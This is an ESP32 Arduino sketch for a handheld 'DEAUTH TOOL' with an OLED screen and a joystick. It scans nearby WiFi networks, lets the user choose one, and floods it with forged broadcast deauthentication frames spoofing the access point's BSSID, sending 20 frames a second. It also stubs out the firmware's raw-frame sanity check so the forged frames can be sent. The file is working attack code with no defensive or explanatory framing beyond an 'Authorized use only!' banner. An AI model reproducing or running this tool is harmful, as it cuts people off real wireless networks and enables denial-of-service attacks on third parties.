#include <WiFi.h>
#include <Adafruit_GFX.h>
#include <Adafruit_SSD1306.h>
#include <esp_wifi.h>

// OLED Configuration
#define SCREEN_WIDTH 128
#define SCREEN_HEIGHT 64
#define OLED_ADDR 0x3C
#define OLED_SDA 21
#define OLED_SCL 22

// Joystick Pins
#define JOY_X 34      // VRx
#define JOY_Y 35      // VRy
#define JOY_SW 32     // Switch button

// Display settings
#define SCREEN_TIMEOUT 10000  // 10 seconds timeout

Adafruit_SSD1306 display(SCREEN_WIDTH, SCREEN_HEIGHT, &Wire, -1);

// WiFi networks list
#define MAX_NETWORKS 30
String networks[MAX_NETWORKS];
uint8_t networkBSSID[MAX_NETWORKS][6];
int32_t networkChannel[MAX_NETWORKS];
int networkCount = 0;
int selectedNetwork = 0;

// Menu states
enum MenuState {
  MENU_MAIN,
  MENU_SCANNING,
  MENU_SCAN_DONE,
  MENU_SELECTING,
  MENU_DEAUTHING,
  MENU_DEAUTH_DONE
};

MenuState currentState = MENU_MAIN;
unsigned long lastActivity = 0;
bool buttonPressed = false;
int deauthCount = 0;

// Deauth packet structure
typedef struct {
  uint8_t frameControl[2];
  uint8_t duration[2];
  uint8_t dest[6];
  uint8_t src[6];
  uint8_t bssid[6];
  uint8_t sequence[2];
  uint8_t reason[2];
} __attribute__((packed)) deauth_frame_t;

// External function for sending raw packets
extern "C" int ieee80211_raw_frame_sanity_check(int32_t arg, int32_t arg2, int32_t arg3) {
  return 0;
}

void setup() {
  Serial.begin(115200);
  
  // Initialize pins
  pinMode(JOY_SW, INPUT_PULLUP);
  
  // Initialize I2C for OLED
  Wire.begin(OLED_SDA, OLED_SCL);
  
  // Initialize OLED
  if(!display.begin(SSD1306_SWITCHCAPVCC, OLED_ADDR)) {
    Serial.println("OLED initialization failed!");
    while(1);
  }
  
  display.clearDisplay();
  display.setTextSize(1);
  display.setTextColor(WHITE);
  
  // Set WiFi to station mode
  WiFi.mode(WIFI_STA);
  WiFi.disconnect();
  delay(100);
  
  showMainMenu();
  lastActivity = millis();
}

void loop() {
  handleJoystick();
  
  // Handle different menu states
  switch(currentState) {
    case MENU_MAIN:
      if(buttonPressed) {
        buttonPressed = false;
        startScan();
      }
      break;
      
    case MENU_SCANNING:
      // Scanning is handled in startScan function
      break;
      
    case MENU_SELECTING:
      handleNetworkSelection();
      break;
      
    case MENU_DEAUTHING:
      // Continuous deauth attack
      performDeauth();
      break;
  }
}

void handleJoystick() {
  static unsigned long lastDebounce = 0;
  int xVal = analogRead(JOY_X);
  int yVal = analogRead(JOY_Y);
  int swVal = digitalRead(JOY_SW);
  
  // Joystick button press (active low)
  if(swVal == LOW && !buttonPressed) {
    delay(50); // Debounce
    if(digitalRead(JOY_SW) == LOW) {
      buttonPressed = true;
      lastActivity = millis();
    }
  }
  
  // Y-axis for up/down navigation (inverted logic)
  if(yVal < 1000) { // Up
    if(currentState == MENU_SELECTING && selectedNetwork > 0) {
      selectedNetwork--;
      displayNetworkList();
      delay(200); // Debounce
    }
    lastActivity = millis();
  }
  else if(yVal > 3000) { // Down
    if(currentState == MENU_SELECTING && selectedNetwork < networkCount - 1) {
      selectedNetwork++;
      displayNetworkList();
      delay(200); // Debounce
    }
    lastActivity = millis();
  }
  
  // Screen timeout
  if(millis() - lastActivity > SCREEN_TIMEOUT && currentState != MENU_MAIN) {
    currentState = MENU_MAIN;
    showMainMenu();
  }
}

void showMainMenu() {
  display.clearDisplay();
  display.setCursor(0, 0);
  display.println("=== DEAUTH TOOL ===");
  display.println();
  display.println("Press joystick");
  display.println("to start scan");
  display.println();
  display.println("Authorized use only!");
  display.display();
}

void startScan() {
  currentState = MENU_SCANNING;
  
  display.clearDisplay();
  display.setCursor(0, 0);
  display.println("Scanning WiFi...");
  display.println();
  display.display();
  
  // Perform WiFi scan
  networkCount = WiFi.scanNetworks();
  
  if(networkCount > MAX_NETWORKS) networkCount = MAX_NETWORKS;
  
  for(int i = 0; i < networkCount; i++) {
    networks[i] = WiFi.SSID(i);
    memcpy(networkBSSID[i], WiFi.BSSID(i), 6);
    networkChannel[i] = WiFi.channel(i);
  }
  
  WiFi.scanDelete();
  
  selectedNetwork = 0;
  currentState = MENU_SELECTING;
  displayNetworkList();
}

void displayNetworkList() {
  display.clearDisplay();
  display.setCursor(0, 0);
  display.println("Select network:");
  display.println("--------------");
  
  int startIdx = max(0, selectedNetwork - 3);
  int endIdx = min(networkCount, startIdx + 4);
  
  for(int i = startIdx; i < endIdx; i++) {
    if(i == selectedNetwork) {
      display.print("> ");
    } else {
      display.print("  ");
    }
    
    String ssid = networks[i];
    if(ssid.length() > 14) {
      ssid = ssid.substring(0, 12) + "..";
    }
    display.println(ssid);
  }
  
  display.println("--------------");
  display.println("Press to deauth");
  display.display();
}

void handleNetworkSelection() {
  if(buttonPressed) {
    buttonPressed = false;
    confirmDeauth();
  }
}

void confirmDeauth() {
  display.clearDisplay();
  display.setCursor(0, 0);
  display.println("Deauth selected?");
  display.println();
  display.print("Target: ");
  String ssid = networks[selectedNetwork];
  if(ssid.length() > 16) {
    ssid = ssid.substring(0, 14) + "..";
  }
  display.println(ssid);
  display.println();
  display.println("Press to confirm");
  display.display();
  
  // Wait for button press to confirm
  unsigned long timeout = millis() + 5000;
  while(millis() < timeout) {
    if(digitalRead(JOY_SW) == LOW) {
      delay(50);
      if(digitalRead(JOY_SW) == LOW) {
        startDeauth();
        return;
      }
    }
    delay(50);
  }
  
  // Timeout - go back to selection
  currentState = MENU_SELECTING;
  displayNetworkList();
}

void startDeauth() {
  currentState = MENU_DEAUTHING;
  deauthCount = 0;
  
  // Configure for deauth attack
  WiFi.mode(WIFI_AP_STA);
  esp_wifi_set_promiscuous(true);
  esp_wifi_set_channel(networkChannel[selectedNetwork], WIFI_SECOND_CHAN_NONE);
  
  display.clearDisplay();
  display.setCursor(0, 0);
  display.println("DEAUTH ATTACK");
  display.println("--------------");
  display.print("Target: ");
  display.println(networks[selectedNetwork].substring(0, 12));
  display.println();
  display.print("Packets: ");
  display.println(deauthCount);
  display.println();
  display.println("Press to stop");
  display.display();
}

void performDeauth() {
  static unsigned long lastPacket = 0;
  
  // Send 20 deauth packets per second
  if(millis() - lastPacket > 50) {
    sendDeauthPacket();
    deauthCount++;
    lastPacket = millis();
    
    // Update display every 10 packets
    if(deauthCount % 10 == 0) {
      updateDeauthDisplay();
    }
  }
  
  // Check for stop button
  if(digitalRead(JOY_SW) == LOW) {
    delay(50);
    if(digitalRead(JOY_SW) == LOW) {
      stopDeauth();
    }
  }
}

void sendDeauthPacket() {
  deauth_frame_t deauth;
  
  // Fill deauth frame
  deauth.frameControl[0] = 0xC0; // Type: deauth
  deauth.frameControl[1] = 0x00;
  deauth.duration[0] = 0x00;
  deauth.duration[1] = 0x00;
  
  // Destination: broadcast
  memset(deauth.dest, 0xFF, 6);
  
  // Source: target AP's BSSID
  memcpy(deauth.src, networkBSSID[selectedNetwork], 6);
  
  // BSSID: target AP's BSSID  
  memcpy(deauth.bssid, networkBSSID[selectedNetwork], 6);
  
  // Sequence (simplified)
  deauth.sequence[0] = 0x00;
  deauth.sequence[1] = 0x00;
  
  // Reason code: 0x07 = Class 3 frame received from nonassociated STA
  deauth.reason[0] = 0x07;
  deauth.reason[1] = 0x00;
  
  // Send the packet
  esp_wifi_80211_tx(WIFI_IF_AP, &deauth, sizeof(deauth), false);
}

void updateDeauthDisplay() {
  display.clearDisplay();
  display.setCursor(0, 0);
  display.println("DEAUTH ACTIVE");
  display.println("--------------");
  display.print("Target: ");
  display.println(networks[selectedNetwork].substring(0, 12));
  display.println();
  display.print("Packets: ");
  display.println(deauthCount);
  display.println();
  display.println("Press to stop");
  display.display();
}

void stopDeauth() {
  esp_wifi_set_promiscuous(false);
  WiFi.mode(WIFI_STA);
  
  display.clearDisplay();
  display.setCursor(0, 0);
  display.println("DEAUTH COMPLETE");
  display.println("--------------");
  display.print("Packets sent: ");
  display.println(deauthCount);
  display.println();
  display.println("Press to return");
  display.display();
  
  currentState = MENU_DEAUTH_DONE;
  
  // Wait for button press to return to main menu
  while(true) {
    if(digitalRead(JOY_SW) == LOW) {
      delay(50);
      if(digitalRead(JOY_SW) == LOW) {
        currentState = MENU_MAIN;
        showMainMenu();
        return;
      }
    }
    delay(50);
  }
}
